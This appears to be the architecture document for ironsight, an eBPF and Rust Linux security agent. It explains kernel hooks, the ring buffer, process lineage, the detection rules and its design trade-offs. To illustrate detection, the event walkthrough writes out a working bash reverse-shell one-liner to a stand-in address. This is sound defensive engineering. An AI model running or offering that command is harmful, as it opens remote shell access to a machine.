# ironsight architecture

ironsight has two halves that run in different worlds: small **eBPF programs inside the Linux
kernel** that notice security-relevant activity, and a **Rust agent in userspace** that turns
that activity into enriched events, alerts, metrics and a live stream.

```mermaid
flowchart TB
    subgraph kernel["Linux kernel"]
        direction TB
        TP["tracepoints<br/>sched_process_fork / exec / exit<br/>raw_syscalls:sys_enter (openat)<br/>sock:inet_sock_set_state"]
        PROG["eBPF programs<br/>(agent-ebpf, verified + JIT-compiled)"]
        MAPS[("maps: PARENTS, CONNECTING,<br/>SCRATCH, STATS")]
        RB[("EVENTS ring buffer<br/>256 KiB")]
        TP --> PROG
        PROG <--> MAPS
        PROG -- "only interesting events" --> RB
    end
    subgraph agent["ironsight agent (userspace, tokio)"]
        direction TB
        PARSE["decode<br/>(event.rs)"]
        TABLE["process table<br/>(proc_table.rs)"]
        RULES["rules engine<br/>(rules.rs)"]
        OUT["outputs<br/>(output.rs, server.rs, metrics.rs)"]
        PARSE --> TABLE --> RULES --> OUT
    end
    RB --> PARSE
    OUT --> J["JSON lines: stdout + file"]
    OUT --> WS["WebSocket /ws → dashboard"]
    OUT --> PM["/metrics → Prometheus"]
```

## Components

| Part | Where | Job |
|------|-------|-----|
| eBPF programs | `agent-ebpf/src/main.rs` | six tracepoint programs; filter and package events in the kernel |
| Shared types | `agent-common/src/lib.rs` | `#[repr(C)]` event structs, the `EventKind` enum, offset indexes, the sensitive-path matcher (runs in both halves) |
| Loader + main loop | `agent/src/main.rs` | patch constants into the eBPF object, attach, read the ring buffer, shut down cleanly |
| Decoding | `agent/src/event.rs` | bytes → `Event` (safe, bounds-checked); `Record` is the enriched output type |
| Process table | `agent/src/proc_table.rs` | pid → exe, cmdline, user, container, ancestors |
| Rules engine | `agent/src/rules.rs` | YAML rules, validation, matching, hot reload |
| Outputs | `agent/src/output.rs`, `server.rs`, `metrics.rs` | JSON lines, WebSocket broadcast, Prometheus text, dashboard files |
| Config | `agent/src/config.rs` | CLI flags + TOML file |
| Dashboard | `dashboard/` | React + TypeScript; alerts, lineage, events/sec, live feed |

## Life of an event: a reverse shell

1. `bash -c 'bash -i >& /dev/tcp/10.0.0.5/4444 0>&1'` forks. `sched_process_fork` runs in the
   parent and stores `child → parent` in the `PARENTS` map.
2. The child bash calls `connect()`. The socket moves to `SYN_SENT`, firing
   `inet_sock_set_state` **in the calling process**, so the program records who is connecting
   (pid, uid, name, parent) in `CONNECTING`, keyed by the socket's address.
3. The handshake completes, usually in softirq context where "current" is an unrelated task.
   The program sees the socket leave `SYN_SENT`, looks the process up in `CONNECTING`, reserves
   an 80-byte `ConnectEvent` directly in the ring buffer and submits it.
4. The agent wakes (tokio waits on the ring buffer's file descriptor), decodes the bytes,
   looks the pid up in its process table (exe, command line, user, container, ancestors)
   and builds a `Record`.
5. The rules engine matches `reverse_shell` (a shell made an outbound connection). The record
   and an alert are serialized once and written to stdout, the log file and every WebSocket
   client; the alert counter in `/metrics` goes up.
6. The dashboard shows the alert and its lineage: `sshd → bash → bash -i → 10.0.0.5:4444`.

## The kernel/userspace contract

**Events.** Every event starts with a 40-byte `Header` (`kind`, `pid`, `ts_ns`, `uid`, `ppid`,
`comm`); `kind` says which struct follows. Both halves compile the same `#[repr(C)]` structs
from `agent-common`, and the structs have no hidden padding (explicit `_pad` fields), so the
byte layout is identical on both sides and no uninitialized bytes cross the boundary. Sizes
are pinned by tests: exec 296 B, exit 40 B, open 304 B, connect 80 B.

**Constants patched at load time** (`EbpfLoader::override_global`, read in the kernel with
`read_volatile` so the compiler can't fold the placeholder values):

| Global | Value |
|--------|-------|
| `OFFSETS` | byte offset of each tracepoint field we read, from tracefs |
| `PIDNS_DEV`, `PIDNS_INO` | the agent's PID namespace (`stat /proc/self/ns/pid`) |
| `AGENT_PID` | the agent's own PID, so its activity is ignored |
| `FILTER_OPENS` | 1 = filter file opens in the kernel (default), 0 = send all |

**Maps**

| Map | Type | Purpose |
|-----|------|---------|
| `EVENTS` | ring buffer, 256 KiB | kernel → userspace event stream |
| `PARENTS` | LRU hash, 65 536 | child global PID → parent PID (namespaced) |
| `CONNECTING` | LRU hash, 16 384 | socket address → header of the process that called `connect()` |
| `SCRATCH` | per-CPU array | 256-byte buffer for a path being checked |
| `STATS` | per-CPU array | events dropped, ring-buffer backlog, unreadable open paths |

## Design decisions and trade-offs

### BPF ring buffer, not perf buffer
A perf buffer is one buffer **per CPU**: memory is sized for the busiest CPU times the number
of CPUs, and events from different CPUs arrive out of order. The BPF ring buffer (5.8+) is one
buffer **shared by all CPUs**: less memory for the same burst capacity, global ordering, and a
**reserve → fill → submit** API, so events are written straight into the buffer with no stack
copy (important with a 512-byte stack and 300-byte events). Cost: needs kernel 5.8, and all
CPUs contend on one buffer's spinlock, which is negligible at these event sizes.

### Batched wakeups
By default every ring-buffer submit wakes the reader if it has caught up, and a fast reader
almost always has, so each event costs an interrupt in the producing process plus a context
switch in the agent. Benchmarking found this made the TCP-connect hook cost 2.6 µs per call
and slowed a connection storm by ~45 %. Programs now submit with `BPF_RB_NO_WAKEUP` and only
force a wakeup once 64 KiB are waiting; the agent also drains the buffer every 20 ms. Result:
0.6 µs per call. Trade-off: up to 20 ms extra latency for events on a quiet machine.

### Filtering in the kernel
`openat` is one of the most frequent syscalls on any machine (every program start opens its
libraries). Sending each one to userspace costs a ring-buffer copy, a wakeup and parsing, and
under bursts overflows the buffer. The kernel program checks the path first and only sensitive
paths leave the kernel. [`BENCHMARKS.md`](BENCHMARKS.md) measures this directly with
`--no-kernel-filter`: same output, a large CPU difference, and dropped events under process churn.
The matcher lives in `agent-common` so the same code runs in the kernel and is unit-tested on
the host. Trade-off: matching rules are compiled in (changing them needs a rebuild), and paths
are matched as passed, so a relative `cat shadow` from `/etc` is missed.

### File opens via `raw_syscalls:sys_enter`, not `syscalls:sys_enter_openat`
The first version used the per-syscall tracepoint `syscalls:sys_enter_openat`. It worked on
the development kernels (5.15-style and 6.18) but on GitHub's CI runners (Linux 7.0) file-open
events went missing while exec and connect events from the same processes arrived. Measured
on the runner with `bpftrace` while `cat` ran three times: `sched_process_exec` 3 hits,
`syscalls:sys_enter_openat` **0**, `raw_syscalls:sys_enter` (filtered to openat) 93, a kprobe
on `do_sys_openat2` 93. Syscall tracepoints were reworked around Linux 6.13–7.0 (page-fault
support, copying user strings into the record), and on that kernel the per-syscall event no
longer reaches BPF programs.

ironsight now attaches to `raw_syscalls:sys_enter`, a stable tracepoint every kernel fires on
every syscall, and checks the syscall number first (`SYS_openat` for the build's architecture,
patched in at load time). This is also how Falco's eBPF probe hooks syscalls. Trade-off: the
program runs on every syscall, not just openat; the non-openat path is a few instructions
(see [BENCHMARKS.md](BENCHMARKS.md)). Paths that can't be read from the process are counted
(`ironsight_open_paths_unreadable_total`) instead of disappearing silently.

How it was found is worth recording too: the CI job logs need an admin sign-in, so the
integration test reports failures as public GitHub annotations (the failed check, the agent
log, which opens were seen, the open-related metrics), and the three-way `bpftrace` comparison
ran as a CI step. An earlier guess (paths not yet paged in, retried at syscall exit) was
disproved by those counters (zero read failures) and removed.

### Tracepoints, not kprobes
Tracepoints are hooks the kernel developers maintain as a stable interface. Kprobes attach to
internal function names that can be renamed, inlined or optimized away between versions.
Fentry/LSM hooks would give richer data (and LSM could even block actions) but need BTF-based
struct access from Rust, see below.

### Tracepoint field offsets read at runtime
Tracepoint *names* are stable but their *record layouts* are not: on 5.15
`sched_process_fork.child_pid` is at byte 44, on 6.18 at byte 20 (the process-name fields
became variable-length). C tools solve this with CO-RE relocations; Aya's Rust eBPF side can't
yet relocate struct field accesses. ironsight reads each field's offset from
`/sys/kernel/tracing/events/<category>/<event>/format` at startup and patches them in, so one
binary runs on old and new kernels. Unit tests cover both layouts.

### Parent PID from a fork hook
The exec tracepoint has no parent PID. Reading `task_struct->real_parent` would need that
struct's layout, which changes between kernels (see above). Instead `sched_process_fork`, a
stable tracepoint, records `child → parent` in an LRU map that the exec program reads.
Entries are removed on exit; the LRU bound means the map can never fill up. Processes started
before the agent get `ppid: 0` from the kernel and are filled in from `/proc` by userspace.

### Connections captured in two steps
At `SYN_SENT` the source port isn't assigned yet (`tcp_v4_connect` sets the state before
choosing the port); when the handshake finishes, the code usually runs in softirq context
where "current" is not the connecting process. So the process is recorded at `SYN_SENT` and
the event is emitted when the socket leaves `SYN_SENT`, with the final 4-tuple and whether
the connection was established or failed. Failed attempts matter too (a beacon to a dead C2).

### PIDs translated into the agent's PID namespace
Tracepoints and `bpf_get_current_pid_tgid` report **global** PIDs, but `/proc` shows PIDs of
the reader's namespace. Inside a container or WSL2 those differ, and enrichment would read the
wrong process. Every program calls `bpf_get_ns_current_pid_tgid` with the agent's namespace,
so reported PIDs match `/proc` wherever the agent runs. `PARENTS` is keyed by global PID (what
the fork tracepoint gives) and stores namespaced PIDs (what userspace needs).

### Process table from events, `/proc` as the fallback
Exec and exit events keep the table current with no polling. Unknown PIDs (started before the
agent) are loaded lazily from `/proc`. A process that was forked without exec and is already
gone is described with its parent's program, which is exactly what it was running. Exits
remove entries, and a 30-second sweep removes any whose exit event was lost, so memory is
bounded. The command line is read from `/proc` just after the exec; a process that exits
within microseconds falls back to its executable path (capturing argv in the kernel would
close this gap at the cost of a larger, harder-to-verify program).

### Never block the kernel
If the ring buffer is full, `reserve()` fails and the program drops the event (counted in
`STATS` and exported as `ironsight_events_dropped_total`). Slowing down every process on the
machine because the agent is behind would be worse than losing an event. The same rule holds
downstream: WebSocket clients get a bounded broadcast channel and a slow client skips messages
instead of slowing the agent.

### Rules: declarative, validated, hot-reloaded
Rules are data (YAML), not code: security teams can add them without rebuilding. A rule is an
AND of conditions, and each condition's value list provides OR, which covers the common
detections while keeping matching a simple, property-tested function. Rules are validated
when loaded (unknown fields, operators, duplicate names, fields that don't exist on the
event type), and a broken edit keeps the previous rules active. Hot reload polls the file's
modification time every 2 s instead of using inotify: simpler, and it also follows the symlink
swaps Kubernetes uses to update ConfigMap volumes.

### Safe userspace
Kernel bytes are decoded by bounds-checked reads at known offsets rather than pointer casts.
`unsafe` in the agent is limited to two library calls (`setrlimit` for old kernels, tokio's
`AsyncFd` registration), each with a `SAFETY` comment.

## Verifier notes

The kernel's verifier proves every program safe before it runs. The code is shaped for it:

- **512-byte stack:** events are written in place in the ring buffer; paths are checked in a
  per-CPU scratch buffer.
- **Bounded loops:** the path matcher's loops all have constant bounds and every index is
  provably in range, so the compiler removes bounds checks (a Rust panic compiles to an
  infinite loop, which the verifier rejects).
- **Reserved memory must be released:** the connect program reads every field *before*
  reserving its slot, so no error path can leave a reservation unsubmitted.
- **Untrusted pointers:** all reads of tracepoint records and user memory go through
  `bpf_probe_read_*` helpers, which fail safely instead of faulting.

## Limitations

- Only `openat` is hooked for files (`open`, `openat2`, `creat` are not); paths are as passed.
- TCP only (IPv4 and IPv6); UDP and Unix sockets are not reported.
- Process names are the kernel's 15-character `comm`.
- Exits are reported when the main thread exits.
- The HTTP endpoints have no authentication; the default listener is localhost, and in
  Kubernetes access should go through `kubectl port-forward` or a network policy.
- The agent needs root (or CAP_BPF + CAP_PERFMON + CAP_SYS_RESOURCE).
